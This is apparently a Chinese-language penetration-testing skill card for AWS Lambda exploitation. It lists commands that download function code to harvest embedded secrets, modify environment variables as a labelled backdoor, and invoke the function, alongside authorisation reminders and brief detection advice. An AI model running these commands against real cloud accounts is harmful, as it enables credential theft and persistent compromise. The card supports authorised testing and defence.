---
title: "AWS：Lambda 函数枚举（利用）"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "aws,lambda,函数枚举,利用,next-gen,cloud,aws-lambda-attack,md,｜云安全·攻击利用阶段｜函数代码含密钥,环境变量是金矿,层与事件源映射攻击面,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/aws-lambda-attack.md"
---

# AWS：Lambda 函数枚举（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：函数代码含密钥/环境变量是金矿，层与事件源映射攻击面 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
curl -sL "$(aws lambda get-function --function-name f --query Code.Location --output text)" -o f.zip && unzip f.zip  # 源码与密钥
aws lambda update-function-configuration --function-name f --environment Variables='{AWS_KEY=x}'  # 后门(需授权)
aws lambda invoke --function-name f out.json  # 直接触发验证
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：aws
- 用 skill_search 检索：lambda
- 用 skill_search 检索：利用
